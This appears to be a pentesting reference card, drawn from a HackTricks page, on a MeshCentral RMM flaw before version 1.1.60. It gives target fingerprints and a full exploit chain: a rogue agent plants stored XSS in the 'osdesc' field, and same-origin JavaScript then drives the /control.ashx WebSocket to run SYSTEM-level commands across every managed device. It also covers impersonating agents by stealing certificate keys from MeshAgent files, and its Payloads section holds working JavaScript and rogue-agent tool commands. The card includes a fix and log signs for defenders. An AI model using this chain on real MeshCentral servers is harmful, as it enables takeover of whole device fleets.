# MeshCentral RMM — Agent-Controlled Stored XSS to Fleet-Wide RCE

`network-services-pentesting/pentesting-web/meshcentral.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/meshcentral.md)

> MeshCentral is a self-hosted RMM where a rogue agent can inject stored XSS into admin-rendered metadata, and same-origin JS in the admin console can drive the privileged control WebSocket to run SYSTEM-level commands across the whole device fleet.

## Fire when you see (fingerprints)
- Admin UI at https://<target>/
- Agent WebSocket channel wss://<target>/agent.ashx
- Admin control WebSocket channel wss://<target>/control.ashx
- MeshCentral version below 1.1.60 (vulnerable; GHSA-c7hr-448w-65px)
- Device-details UI rendering agent-fed fields (device name, osdesc, OS description, volume labels, sensor names)


## Detection
- Fingerprint MeshCentral and inspect both /agent.ashx and /control.ashx traffic
- Test whether agent-controlled fields reflect in device details, sharing dialogs, file-browser metadata, or permission dialogs
- Capture the JSON actions the browser UI sends over WebSocket and replay after XSS
- On a compromised endpoint, check ACLs on MeshAgent.msh and MeshAgent.db


## Exploitation
- Rogue/compromised agent injects HTML/JS into osdesc inside the coreinfo message; executes in admin origin when admin opens device details
- Stored XSS -> same-origin JS opens the privileged /control.ashx WebSocket with the victim admin session auto-attached by the browser
- Enumerate nodes (action:'nodes') then dispatch remote commands (action:'runcommands') through the management plane
- Agent impersonation: read locally-readable MeshAgent.msh / MeshAgent.db (server URL, MeshID/ServerID/NodeID, agent cert + private key) to re-register/impersonate the node


## Escalation
- runAsUser:0 requests execution as SYSTEM/root
- type:0 = cmd/shell, type:2 = PowerShell
- Single admin-origin XSS => fleet-wide command execution across all nodes visible to the admin session


## Payloads
```
const ws = new WebSocket(location.origin.replace(/^http/, 'ws') + '/control.ashx')
ws.send(JSON.stringify({action:'nodes',responseid:'poc'}))
ws.send(JSON.stringify({action:'runcommands',nodeids:[nodeId],type:0,cmds:'whoami > C:\\pwned.txt',runAsUser:0,responseid:'rce-'+nodeId}))
uv run extract_agent_identity.py /path/to/MeshCentral/ -o client.json
uv run rogue_agent.py -s mesh.lab.local --identity client.json
```


## Tools
- MeshCentral-RogueAgent (extract_agent_identity.py, rogue_agent.py)
- Frida/manual WebSocket replay (browser WebSocket primitive)


## Notes
- Agent authentication handshake vs /agent.ashx: recover TLS cert hash -> Cmd1(nonce+certhash) -> Cmd4(trust server/skip sig) -> recv server Cmd1 nonce -> Cmd2(agent cert + RSA-SHA384 sig) -> Cmd3(agent info) -> wait Cmd4 confirm
- General RMM/MDM lesson: stored XSS in a management console often equals authenticated API abuse + RCE because the platform already exposes privileged operator actions
- Fix: upgrade to MeshCentral 1.1.60+ (PR #7823); defenders watch logs for unexpected runcommands, runAsUser:0, mass node enumeration before dispatch, whoami > C:\pwned.txt


## Related
- xss-cross-site-scripting
- websocket-attacks
